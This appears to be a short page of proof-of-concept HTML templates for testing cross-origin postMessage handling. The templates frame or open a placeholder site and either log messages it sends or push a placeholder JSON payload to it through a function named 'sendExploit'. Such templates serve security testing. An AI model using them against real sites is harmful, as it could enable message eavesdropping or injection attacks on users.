
# PoC examples

### Iframe site and receive message from it
```html
<html>
<body>
<script>
    function recvMessage(event){
        var msg;
        msg  = "Message from : " + event.origin;
        msg += "\nContaining : " + JSON.stringify(event.data);
        alert(msg);
    }
    window.addEventListener("message", recvMessage);
</script>
<iframe src="https://www.example.com/"></iframe>
</body>
</html>
```

### Iframe site and send message to it
```html
<html>
<body>
<iframe src="https://www.example.com/"></iframe>
<script>
    function sendExploit() {
        var payload = {"key1":"val1","key2":"val2"};
        target.postMessage(JSON.stringify(payload),"*");
    }
    var target = document.getElementsByTagName("iframe")[0].contentWindow;
    setTimeout(sendExploit,3000); // wait 3 seconds to allow the page to load
</script>
</body>
</html>
```

### Open site and receive a message from it
```html
<html>
<body>
<script>
    function recvMessage(event){
        var msg;
        msg  = "Message from : " + event.origin;
        msg += "\nContaining : " + JSON.stringify(event.data);
        alert(msg);
    }
    window.addEventListener("message", recvMessage);
    var target = window.open("https://www.example.com/");
</script>
</body>
</html>
```

### Open site and send a message to it
```html
<html>
<body>
<script>
    var target = window.open("https://www.example.com/");
    function sendExploit() {
        var payload = {"key1":"val1","key2":"val2"};
        target.postMessage(JSON.stringify(payload),"*");
    }
    setTimeout(sendExploit,3000); // wait 3 seconds to allow the page to load
</script>
</body>
</html>
```
